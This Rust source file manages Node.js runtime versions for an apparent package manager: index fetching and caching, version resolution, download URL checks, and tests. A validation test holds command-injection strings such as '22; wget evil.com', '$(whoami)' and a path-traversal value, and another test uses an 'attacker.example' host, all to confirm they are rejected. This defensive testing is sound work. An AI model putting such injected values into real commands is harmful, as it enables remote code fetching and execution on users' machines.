//! Node.js version management — index fetching, version resolution, install/uninstall.

use crate::download;
use crate::platform::Platform;
use lpm_common::{LpmError, LpmRoot};
use serde::Deserialize;
use std::path::PathBuf;

const NODE_DIST_BASE_URL: &str = "https://nodejs.org/dist";

/// A single Node.js release from the distribution index.
#[derive(Debug, Clone, Deserialize)]
pub struct NodeRelease {
    /// Version string with 'v' prefix (e.g., "v22.5.0")
    pub version: String,
    /// Release date (e.g., "2024-07-17")
    pub date: String,
    /// Whether this is an LTS release
    pub lts: LtsField,
    /// Optional distribution base URL override used by tests and mirrors.
    #[serde(skip)]
    pub dist_base_url: Option<String>,
}

/// The `lts` field can be `false` or a string like `"Jod"`.
#[derive(Debug, Clone, Deserialize)]
#[serde(untagged)]
pub enum LtsField {
    Bool(bool),
    Name(String),
}

impl LtsField {
    pub fn is_lts(&self) -> bool {
        match self {
            LtsField::Bool(b) => *b,
            LtsField::Name(_) => true,
        }
    }

    pub fn name(&self) -> Option<&str> {
        match self {
            LtsField::Name(s) => Some(s),
            _ => None,
        }
    }
}

impl NodeRelease {
    /// Version without the 'v' prefix.
    pub fn version_bare(&self) -> &str {
        self.version.strip_prefix('v').unwrap_or(&self.version)
    }

    fn dist_base_url(&self) -> String {
        std::env::var("LPM_NODE_DIST_BASE_URL")
            .ok()
            .as_deref()
            .or(self.dist_base_url.as_deref())
            .unwrap_or(NODE_DIST_BASE_URL)
            .trim_end_matches('/')
            .to_string()
    }

    /// Download URL for this release on the given platform.
    ///
    /// e.g., `https://nodejs.org/dist/v22.5.0/node-v22.5.0-darwin-arm64.tar.gz`
    pub fn download_url(&self, platform: &Platform) -> Result<reqwest::Url, LpmError> {
        let ext = if platform.os == "win" {
            "zip"
        } else {
            "tar.gz"
        };
        let dist_base_url = self.dist_base_url();
        parse_runtime_download_url(&format!(
            "{dist_base_url}/{}/node-{}-{}.{ext}",
            self.version,
            self.version,
            platform.node_suffix(),
        ))
    }

    /// Expected SHA256 checksums URL.
    ///
    /// e.g., `https://nodejs.org/dist/v22.5.0/SHASUMS256.txt`
    pub fn shasums_url(&self) -> Result<reqwest::Url, LpmError> {
        parse_runtime_download_url(&format!(
            "{}/{}/SHASUMS256.txt",
            self.dist_base_url(),
            self.version
        ))
    }
}

fn parse_runtime_download_url(raw: &str) -> Result<reqwest::Url, LpmError> {
    let url = reqwest::Url::parse(raw)
        .map_err(|error| LpmError::Network(format!("invalid runtime download URL: {error}")))?;
    let loopback_http = url.scheme() == "http"
        && url.host_str().is_some_and(|host| {
            host.eq_ignore_ascii_case("localhost")
                || host
                    .parse::<std::net::IpAddr>()
                    .is_ok_and(|address| address.is_loopback())
        });
    if url.scheme() != "https" && !loopback_http {
        return Err(LpmError::Network(format!(
            "runtime download URL must use HTTPS: {url}"
        )));
    }
    if !url.username().is_empty() || url.password().is_some() {
        return Err(LpmError::Network(
            "runtime download URL must not contain credentials".into(),
        ));
    }
    Ok(url)
}

/// Base directory for LPM runtime storage.
pub fn runtimes_dir() -> Result<PathBuf, LpmError> {
    Ok(LpmRoot::from_env()?.root().join("runtimes"))
}

/// Directory for a specific installed Node.js version.
///
/// Returns `~/.lpm/runtimes/node/{version}/`
pub fn node_version_dir(version: &str) -> Result<PathBuf, LpmError> {
    validate_exact_version(version)?;
    Ok(runtimes_dir()?.join("node").join(version))
}

pub(crate) fn validate_exact_version(version: &str) -> Result<(), LpmError> {
    lpm_semver::Version::parse(version).map_err(|_| {
        LpmError::InvalidVersion(format!(
            "invalid managed runtime version '{version}': expected an exact semantic version"
        ))
    })?;
    Ok(())
}

/// Path to the `node` binary for a specific installed version.
pub fn node_binary_path(version: &str) -> Result<PathBuf, LpmError> {
    let dir = node_version_dir(version)?;
    if cfg!(windows) {
        Ok(dir.join("node.exe"))
    } else {
        Ok(dir.join("bin").join("node"))
    }
}

/// Path to the `bin/` directory for a specific installed version.
pub fn node_bin_dir(version: &str) -> Result<PathBuf, LpmError> {
    let dir = node_version_dir(version)?;
    if cfg!(windows) {
        Ok(dir)
    } else {
        Ok(dir.join("bin"))
    }
}

/// Check if a Node.js version is installed.
pub fn is_installed(version: &str) -> bool {
    node_binary_path(version).is_ok_and(|path| is_executable_file(&path))
}

pub(crate) fn is_executable_file(path: &std::path::Path) -> bool {
    let Ok(metadata) = std::fs::symlink_metadata(path) else {
        return false;
    };
    if !metadata.is_file() {
        return false;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;

        metadata.permissions().mode() & 0o111 != 0
    }
    #[cfg(not(unix))]
    {
        true
    }
}

/// List all installed Node.js versions.
pub fn list_installed() -> Result<Vec<String>, LpmError> {
    let node_dir = runtimes_dir()?.join("node");
    let entries = match std::fs::read_dir(&node_dir) {
        Ok(entries) => entries,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(error) => return Err(error.into()),
    };

    let mut versions = Vec::new();
    let mut binary_path = PathBuf::with_capacity(node_dir.as_os_str().len() + 64);
    for entry in entries {
        let entry = entry?;
        if !entry.file_type()?.is_dir() {
            continue;
        }
        let name = entry.file_name();
        let Some(version) = name.to_str() else {
            continue;
        };
        if validate_exact_version(version).is_err() {
            continue;
        }
        binary_path.clear();
        binary_path.push(&node_dir);
        binary_path.push(&name);
        if cfg!(windows) {
            binary_path.push("node.exe");
        } else {
            binary_path.push("bin");
            binary_path.push("node");
        }
        if is_executable_file(&binary_path) {
            versions.push(version.to_string());
        }
    }

    versions.sort_by(|a, b| compare_versions(b, a)); // newest first
    Ok(versions)
}

/// Fetch the Node.js release index.
///
/// Caches to `~/.lpm/runtimes/index-cache.json` with a 1-hour TTL.
pub fn fetch_index<'fut>(
    client: &'fut reqwest::Client,
) -> lpm_common::BoxFuture<'fut, Result<Vec<NodeRelease>, LpmError>> {
    Box::pin(async move {
        let cache_path = runtimes_dir()?.join("index-cache.json");

        if let Some(releases) = read_cached_index(false) {
            return Ok(releases);
        }

        // Fetch fresh index
        tracing::debug!("fetching node.js release index");
        let body = lpm_http::retry_transient_http_bounded(
            lpm_http::DEFAULT_TRANSIENT_HTTP_MAX_ELAPSED,
            || async {
                let resp = match client
                    .get("https://nodejs.org/dist/index.json")
                    .send()
                    .await
                {
                    Ok(resp) => resp,
                    Err(e) => {
                        let err = LpmError::Network(format!(
                            "failed to fetch node index: {}",
                            lpm_http::display_error(&e)
                        ));
                        return if lpm_http::is_transient_reqwest_error(&e) {
                            lpm_http::TransientHttpOutcome::Retry {
                                error: err,
                                retry_after: None,
                            }
                        } else {
                            lpm_http::TransientHttpOutcome::Permanent(err)
                        };
                    }
                };

                if !resp.status().is_success() {
                    let status = resp.status();
                    let headers = resp.headers().clone();
                    let err = LpmError::Http {
                        status: status.as_u16(),
                        message: "failed to fetch node.js release index".into(),
                    };
                    return if lpm_http::is_transient_http_status(status, &headers) {
                        lpm_http::TransientHttpOutcome::Retry {
                            error: err,
                            retry_after: lpm_http::bounded_retry_after(&headers),
                        }
                    } else {
                        lpm_http::TransientHttpOutcome::Permanent(err)
                    };
                }

                match lpm_http::read_body_capped(
                    resp,
                    lpm_common::STATE_FILE_SIZE_CAP_BYTES as usize,
                )
                .await
                {
                    Ok(body) => lpm_http::TransientHttpOutcome::Done(body),
                    Err(e) => {
                        let retryable = e.is_transient();
                        let err = LpmError::Network(format!("failed to read node index body: {e}"));
                        if retryable {
                            lpm_http::TransientHttpOutcome::Retry {
                                error: err,
                                retry_after: None,
                            }
                        } else {
                            lpm_http::TransientHttpOutcome::Permanent(err)
                        }
                    }
                }
            },
        )
        .await?;

        let releases: Vec<NodeRelease> = serde_json::from_slice(&body)
            .map_err(|e| LpmError::Runtime(format!("failed to parse node index: {e}")))?;

        // Cache it without exposing a truncate-then-write window.
        if let Some(parent) = cache_path.parent() {
            let _ = std::fs::create_dir_all(parent);
        }
        let _ = download::write_restricted_file(&cache_path, &body);

        Ok(releases)
    })
}

fn read_cached_index(allow_stale: bool) -> Option<Vec<NodeRelease>> {
    let cache_path = runtimes_dir().ok()?.join("index-cache.json");
    let modified = std::fs::metadata(&cache_path).ok()?.modified().ok()?;
    if !allow_stale
        && std::time::SystemTime::now()
            .duration_since(modified)
            .unwrap_or_default()
            .as_secs()
            >= 3600
    {
        return None;
    }
    let bytes =
        lpm_common::read_capped_state_file(&cache_path, lpm_common::STATE_FILE_SIZE_CAP_BYTES)
            .ok()??;
    serde_json::from_slice(&bytes).ok()
}

/// Returns true when a cached Node.js release index is present on disk
/// (even if stale), allowing channel specs such as `lts/*` to be evaluated
/// offline.
pub fn has_cached_index() -> bool {
    read_cached_index(true).is_some()
}

/// Check whether the local cached Node.js release index (if present, even if
/// stale) contains at least one release matching `spec`.
/// Returns `None` if no local cached index is available.
pub fn cached_index_matches_spec(spec: &str) -> Option<bool> {
    let releases = read_cached_index(true)?;
    Some(resolve_version(&releases, spec).is_some())
}

pub(crate) fn find_matching_cached_channel(spec: &str, installed: &[String]) -> Option<String> {
    if spec.trim().eq_ignore_ascii_case("latest") {
        return find_matching_installed("*", installed);
    }
    if !is_channel_spec(spec) {
        return None;
    }
    let mut releases = read_cached_index(true)?;
    let installed: std::collections::HashSet<_> = installed.iter().map(String::as_str).collect();
    releases.retain(|release| installed.contains(release.version_bare()));
    resolve_version(&releases, spec).map(|release| release.version_bare().to_owned())
}

/// Result of matching installed Node versions for the lockfile runtime sync
/// stamp, including whether a channel selector fell back to uncached mode.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SyncStampInstalledMatches {
    pub versions: Vec<String>,
    pub channel_index_uncached: bool,
}

/// Return every version in `installed` that satisfies `spec`, loading the
/// cached Node release index at most once for channel selectors (`lts`,
/// `lts/*`, `lts/<name>`). When `spec` is a channel selector and no cached
/// index exists, returns all `installed` versions with
/// `channel_index_uncached = true` so transitioning to a cached index always
/// invalidates the sync stamp.
pub fn matching_installed_for_sync_stamp(
    spec: &str,
    installed: &[String],
) -> SyncStampInstalledMatches {
    let trimmed = spec.trim();
    if trimmed.eq_ignore_ascii_case("latest") {
        let mut all = installed.to_vec();
        all.sort_unstable();
        return SyncStampInstalledMatches {
            versions: all,
            channel_index_uncached: false,
        };
    }
    if is_channel_spec(trimmed) {
        let Some(releases) = read_cached_index(true) else {
            let mut all = installed.to_vec();
            all.sort_unstable();
            return SyncStampInstalledMatches {
                versions: all,
                channel_index_uncached: true,
            };
        };
        let codename = lts_codename(trimmed);
        let matching_release_versions: std::collections::HashSet<&str> = releases
            .iter()
            .filter(|release| match codename {
                Some("*") | None => release.lts.is_lts(),
                Some(name) => release
                    .lts
                    .name()
                    .is_some_and(|lts| lts.eq_ignore_ascii_case(name)),
            })
            .map(NodeRelease::version_bare)
            .collect();
        let mut out: Vec<String> = installed
            .iter()
            .filter(|v| matching_release_versions.contains(v.as_str()))
            .cloned()
            .collect();
        out.sort_unstable();
        return SyncStampInstalledMatches {
            versions: out,
            channel_index_uncached: false,
        };
    }
    let Ok(range) = lpm_semver::StrictVersionReq::parse(trimmed) else {
        return SyncStampInstalledMatches {
            versions: Vec::new(),
            channel_index_uncached: false,
        };
    };
    let mut out: Vec<String> = installed
        .iter()
        .filter(|raw| lpm_semver::Version::parse(raw).is_ok_and(|v| range.matches(&v)))
        .cloned()
        .collect();
    out.sort_unstable();
    SyncStampInstalledMatches {
        versions: out,
        channel_index_uncached: false,
    }
}

/// Validate an explicit runtime selector before lookup or persistence.
pub fn validate_version_spec(spec: &str) -> Result<(), LpmError> {
    let valid = !spec.chars().any(char::is_control)
        && (is_channel_spec(spec)
            || lpm_semver::StrictVersionReq::parse(spec).is_ok_and(|range| !range.is_empty()));
    if !valid {
        return Err(LpmError::InvalidVersionRange(format!(
            "invalid runtime version selector '{spec}'"
        )));
    }
    Ok(())
}

pub fn is_channel_spec(spec: &str) -> bool {
    let spec = spec.trim();
    spec.eq_ignore_ascii_case("latest")
        || spec.eq_ignore_ascii_case("lts")
        || lts_codename(spec).is_some()
}

fn lts_codename(spec: &str) -> Option<&str> {
    let (channel, name) = spec.split_once('/')?;
    (channel.eq_ignore_ascii_case("lts")
        && (name == "*" || (!name.is_empty() && name.bytes().all(|b| b.is_ascii_alphabetic()))))
    .then_some(name)
}

/// Resolve the highest release that satisfies a version selector or Node channel.
pub fn resolve_version(releases: &[NodeRelease], spec: &str) -> Option<NodeRelease> {
    validate_version_spec(spec).ok()?;
    let spec = spec.trim();
    let codename = lts_codename(spec);
    let lts = spec.eq_ignore_ascii_case("lts") || codename.is_some();
    let channel = is_channel_spec(spec);
    let range = if channel {
        None
    } else {
        Some(lpm_semver::StrictVersionReq::parse(spec).ok()?)
    };
    releases
        .iter()
        .filter_map(|release| {
            let version = lpm_semver::Version::parse(release.version_bare()).ok()?;
            let matches = if channel {
                version.pre_release().is_empty()
                    && (!lts || release.lts.is_lts())
                    && codename.is_none_or(|name| {
                        name == "*"
                            || release
                                .lts
                                .name()
                                .is_some_and(|actual| actual.eq_ignore_ascii_case(name))
                    })
            } else {
                range.as_ref().is_some_and(|range| range.matches(&version))
            };
            matches.then_some((release, version))
        })
        .max_by(|(_, a), (_, b)| a.cmp(b))
        .map(|(release, _)| release.clone())
}

/// Compare two version strings using `lpm_semver::Version` for correct semver ordering.
///
/// Falls back to lexicographic comparison if either version fails to parse
/// (should not happen for versions from the Node.js index or installed directories).
pub(crate) fn compare_versions(a: &str, b: &str) -> std::cmp::Ordering {
    match (lpm_semver::Version::parse(a), lpm_semver::Version::parse(b)) {
        (Ok(va), Ok(vb)) => va.cmp(&vb),
        _ => a.cmp(b),
    }
}

/// Find the best matching installed version for a version spec.
///
/// Supports:
/// 1. Exact versions ("22.5.0")
/// 2. Partial versions ("22", "22.5")
/// 3. Semver ranges (">=20.10.0", "^22", "~20.17.0")
///
/// Always returns the **highest** satisfying installed version, regardless of input order.
pub fn find_matching_installed(spec: &str, installed: &[String]) -> Option<String> {
    let range = lpm_semver::StrictVersionReq::parse(spec).ok()?;
    installed
        .iter()
        .filter_map(|raw| {
            let version = lpm_semver::Version::parse(raw).ok()?;
            range.matches(&version).then_some((raw, version))
        })
        .max_by(|(_, a), (_, b)| a.cmp(b))
        .map(|(raw, _)| raw.clone())
}

/// Remove an installed Node.js version.
pub fn uninstall(version: &str) -> Result<(), LpmError> {
    let dir = node_version_dir(version)?;
    let _lock =
        lpm_common::acquire_single_file_exclusive_lock(download::runtime_install_lock_path(&dir)?)?;
    if dir.exists() {
        std::fs::remove_dir_all(&dir)?;
        crate::effective_runtime::invalidate_effective_runtime_cache();
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn managed_node_selectors_reject_garbage_and_contradictions() {
        for spec in ["22 foo", ">=22 garbage", "22 || nonsense", ">=22 <20"] {
            assert!(validate_version_spec(spec).is_err(), "{spec}");
        }
    }

    #[test]
    fn node_release_selection_supports_ranges_and_ignores_index_order() {
        let mut releases = sample_releases();
        releases.reverse();
        for spec in ["22", "^22", ">=22 <23", "22.X", "latest"] {
            assert_eq!(
                resolve_version(&releases, spec).map(|r| r.version),
                Some("v22.5.0".to_owned()),
                "{spec}"
            );
        }
    }

    #[test]
    fn node_lts_selection_preserves_the_requested_codename() {
        let releases = sample_releases();
        assert_eq!(
            resolve_version(&releases, "lts/hydrogen").map(|r| r.version),
            Some("v18.20.4".into())
        );
    }

    fn sample_releases() -> Vec<NodeRelease> {
        vec![
            NodeRelease {
                version: "v22.5.0".into(),
                date: "2024-07-17".into(),
                lts: LtsField::Bool(false),
                dist_base_url: None,
            },
            NodeRelease {
                version: "v22.4.1".into(),
                date: "2024-07-08".into(),
                lts: LtsField::Bool(false),
                dist_base_url: None,
            },
            NodeRelease {
                version: "v20.18.0".into(),
                date: "2024-10-03".into(),
                lts: LtsField::Name("Iron".into()),
                dist_base_url: None,
            },
            NodeRelease {
                version: "v20.17.0".into(),
                date: "2024-08-21".into(),
                lts: LtsField::Name("Iron".into()),
                dist_base_url: None,
            },
            NodeRelease {
                version: "v18.20.4".into(),
                date: "2024-08-07".into(),
                lts: LtsField::Name("Hydrogen".into()),
                dist_base_url: None,
            },
        ]
    }

    #[test]
    fn resolve_exact_version() {
        let releases = sample_releases();
        let r = resolve_version(&releases, "22.5.0").unwrap();
        assert_eq!(r.version, "v22.5.0");
    }

    #[test]
    fn resolve_major_version() {
        let releases = sample_releases();
        let r = resolve_version(&releases, "22").unwrap();
        assert_eq!(r.version, "v22.5.0"); // latest 22.x
    }

    #[test]
    fn resolve_version_rejects_remote_release_with_path_like_version() {
        let releases = vec![NodeRelease {
            version: "v../../outside".into(),
            date: "2026-08-30".into(),
            lts: LtsField::Bool(false),
            dist_base_url: None,
        }];

        assert!(resolve_version(&releases, "latest").is_none());
    }

    #[test]
    fn node_version_dir_rejects_non_semver_path_component() {
        let error = node_version_dir("../outside").expect_err("path-like version must be rejected");

        assert!(error.to_string().contains("runtime version"));
    }

    #[cfg(unix)]
    #[test]
    fn executable_file_rejects_symbolic_links() {
        use std::os::unix::fs::{PermissionsExt, symlink};

        let directory = tempfile::tempdir().unwrap();
        let target = directory.path().join("target");
        let link = directory.path().join("node");
        std::fs::write(&target, "executable").unwrap();
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o755)).unwrap();
        symlink(&target, &link).unwrap();

        assert!(!is_executable_file(&link));
    }

    #[test]
    fn remote_index_cannot_override_the_node_distribution_origin() {
        let release: NodeRelease = serde_json::from_value(serde_json::json!({
            "version": "v22.12.0",
            "date": "2026-08-30",
            "lts": false,
            "dist_base_url": "https://attacker.example/node"
        }))
        .unwrap();

        assert_eq!(release.dist_base_url.as_deref(), None);
    }

    #[test]
    fn resolve_major_minor() {
        let releases = sample_releases();
        let r = resolve_version(&releases, "20.17").unwrap();
        assert_eq!(r.version, "v20.17.0");
    }

    #[test]
    fn resolve_lts() {
        let releases = sample_releases();
        let r = resolve_version(&releases, "lts").unwrap();
        assert_eq!(r.version, "v20.18.0"); // first LTS
    }

    #[test]
    fn resolve_latest() {
        let releases = sample_releases();
        let r = resolve_version(&releases, "latest").unwrap();
        assert_eq!(r.version, "v22.5.0");
    }

    #[test]
    fn resolve_with_v_prefix() {
        let releases = sample_releases();
        let r = resolve_version(&releases, "v22.5.0").unwrap();
        assert_eq!(r.version, "v22.5.0");
    }

    #[test]
    fn lts_field_detection() {
        assert!(!LtsField::Bool(false).is_lts());
        assert!(LtsField::Name("Iron".into()).is_lts());
        assert_eq!(LtsField::Name("Iron".into()).name(), Some("Iron"));
    }

    #[test]
    fn find_matching_exact() {
        let installed = vec!["22.22.2".into(), "20.20.2".into()];
        assert_eq!(
            find_matching_installed("22.22.2", &installed),
            Some("22.22.2".into())
        );
    }

    #[test]
    fn find_matching_major_prefix() {
        let installed = vec!["22.22.2".into(), "20.20.2".into()];
        assert_eq!(
            find_matching_installed("22", &installed),
            Some("22.22.2".into())
        );
    }

    #[test]
    fn find_matching_major_minor_prefix() {
        let installed = vec!["22.22.2".into(), "20.20.2".into()];
        assert_eq!(
            find_matching_installed("20.20", &installed),
            Some("20.20.2".into())
        );
    }

    #[test]
    fn find_matching_full_version_does_not_downgrade_to_same_major() {
        let installed = vec!["20.5.0".into(), "18.20.4".into()];
        assert_eq!(find_matching_installed("20.10.0", &installed), None);
    }

    #[test]
    fn find_matching_range_spec_uses_semver_matching() {
        let installed = vec!["20.5.0".into(), "20.11.0".into(), "18.20.4".into()];
        assert_eq!(
            find_matching_installed(">=20.10.0", &installed),
            Some("20.11.0".into())
        );
    }

    #[test]
    fn find_matching_no_match() {
        let installed = vec!["22.22.2".into(), "20.20.2".into()];
        assert_eq!(find_matching_installed("18", &installed), None);
    }

    #[test]
    fn download_url_format() {
        let r = NodeRelease {
            version: "v22.5.0".into(),
            date: "2024-07-17".into(),
            lts: LtsField::Bool(false),
            dist_base_url: None,
        };
        let p = Platform {
            os: "darwin",
            arch: "arm64",
        };
        let url = r.download_url(&p).unwrap();
        assert_eq!(
            url.as_str(),
            "https://nodejs.org/dist/v22.5.0/node-v22.5.0-darwin-arm64.tar.gz"
        );
    }

    #[test]
    fn download_url_format_windows_uses_zip() {
        let r = NodeRelease {
            version: "v22.5.0".into(),
            date: "2024-07-17".into(),
            lts: LtsField::Bool(false),
            dist_base_url: None,
        };
        let p = Platform {
            os: "win",
            arch: "x64",
        };
        let url = r.download_url(&p).unwrap();
        assert_eq!(
            url.as_str(),
            "https://nodejs.org/dist/v22.5.0/node-v22.5.0-win-x64.zip",
            "Windows download URL must use .zip, not .tar.gz"
        );
    }

    #[test]
    fn download_url_format_linux_uses_tar_gz() {
        let r = NodeRelease {
            version: "v20.18.0".into(),
            date: "2024-10-03".into(),
            lts: LtsField::Name("Iron".into()),
            dist_base_url: None,
        };
        let p = Platform {
            os: "linux",
            arch: "x64",
        };
        let url = r.download_url(&p).unwrap();
        assert_eq!(
            url.as_str(),
            "https://nodejs.org/dist/v20.18.0/node-v20.18.0-linux-x64.tar.gz"
        );
    }

    #[test]
    fn download_and_shasums_urls_honor_custom_dist_base_url() {
        let r = NodeRelease {
            version: "v22.12.0".into(),
            date: "2026-04-15".into(),
            lts: LtsField::Name("Jod".into()),
            dist_base_url: Some("http://127.0.0.1:4010/node-dist/".into()),
        };
        let p = Platform {
            os: "darwin",
            arch: "arm64",
        };

        assert_eq!(
            r.download_url(&p).unwrap().as_str(),
            "http://127.0.0.1:4010/node-dist/v22.12.0/node-v22.12.0-darwin-arm64.tar.gz"
        );
        assert_eq!(
            r.shasums_url().unwrap().as_str(),
            "http://127.0.0.1:4010/node-dist/v22.12.0/SHASUMS256.txt"
        );
    }

    // Version spec validation
    #[test]
    fn validate_version_spec_valid() {
        assert!(validate_version_spec("22").is_ok());
        assert!(validate_version_spec("22.5.0").is_ok());
        assert!(validate_version_spec("lts").is_ok());
        assert!(validate_version_spec("latest").is_ok());
        assert!(validate_version_spec(">=22.0.0").is_ok());
        assert!(validate_version_spec("^20").is_ok());
        assert!(validate_version_spec("~18.0.0").is_ok());
        assert!(validate_version_spec(">=20.0.0 <22.0.0").is_ok());
        assert!(validate_version_spec("20.0.0 || 22.0.0").is_ok());
    }

    #[test]
    fn validate_version_spec_injection() {
        assert!(validate_version_spec("22; wget evil.com").is_err());
        assert!(validate_version_spec("../../etc").is_err());
        assert!(validate_version_spec("").is_err());
        assert!(validate_version_spec("22\0bad").is_err());
        assert!(validate_version_spec("$(whoami)").is_err());
        assert!(validate_version_spec("22`id`").is_err());
    }

    // find_matching_installed must return highest, not first
    #[test]
    fn find_matching_installed_returns_highest_not_first() {
        let installed = vec![
            "22.1.0".to_string(),
            "22.5.0".to_string(),
            "22.3.0".to_string(),
        ];
        // Must return 22.5.0 (highest), not 22.1.0 (first)
        assert_eq!(
            find_matching_installed("22", &installed),
            Some("22.5.0".into())
        );
    }

    // compare_versions using lpm_semver
    #[test]
    fn compare_versions_correctness() {
        use std::cmp::Ordering;
        assert_eq!(compare_versions("22.5.0", "22.4.1"), Ordering::Greater);
        assert_eq!(compare_versions("22.4.1", "22.5.0"), Ordering::Less);
        assert_eq!(compare_versions("22.5.0", "22.5.0"), Ordering::Equal);
        assert_eq!(compare_versions("20.18.0", "22.5.0"), Ordering::Less);
    }

    // Corrupted cache file must not prevent future operations
    #[test]
    fn corrupted_cache_json_is_ignored() {
        // If index-cache.json contains invalid JSON, fetch_index should re-fetch
        // (in unit test context it will fail on the network call, but the important
        // thing is that it doesn't panic or return the corrupted data).
        let dir = tempfile::tempdir().unwrap();
        let cache_path = dir.path().join("index-cache.json");

        // Write corrupted JSON
        std::fs::write(&cache_path, b"{ truncated").unwrap();

        // The serde_json parse should fail, so it won't return corrupted data
        let content = std::fs::read_to_string(&cache_path).unwrap();
        let result = serde_json::from_str::<Vec<NodeRelease>>(&content);
        assert!(
            result.is_err(),
            "corrupted cache JSON must not parse successfully"
        );
    }

    // Atomic cache write leaves only the destination.
    #[test]
    fn atomic_cache_write_cleans_up_temp() {
        let dir = tempfile::tempdir().unwrap();
        let cache_path = dir.path().join("index-cache.json");
        let temp_path = cache_path.with_extension("json.tmp");

        let body = r#"[{"version":"v22.5.0","date":"2024-07-17","lts":false}]"#;
        download::write_restricted_file(&cache_path, body.as_bytes()).unwrap();
        assert!(
            !temp_path.exists(),
            "predictable legacy temp file must not be created"
        );
        assert!(cache_path.exists(), "cache file should exist after rename");

        // Verify the content is valid JSON
        let content = std::fs::read_to_string(&cache_path).unwrap();
        let releases: Vec<NodeRelease> = serde_json::from_str(&content).unwrap();
        assert_eq!(releases.len(), 1);
        assert_eq!(releases[0].version, "v22.5.0");
    }

    // Cache file permissions on Unix
    #[cfg(unix)]
    #[test]
    fn cache_file_has_restricted_permissions() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("test-cache.json");

        download::write_restricted_file(&file, b"{}").unwrap();
        let mode = std::fs::metadata(&file).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600, "cache file should be 0o600, got {mode:o}");
    }
}
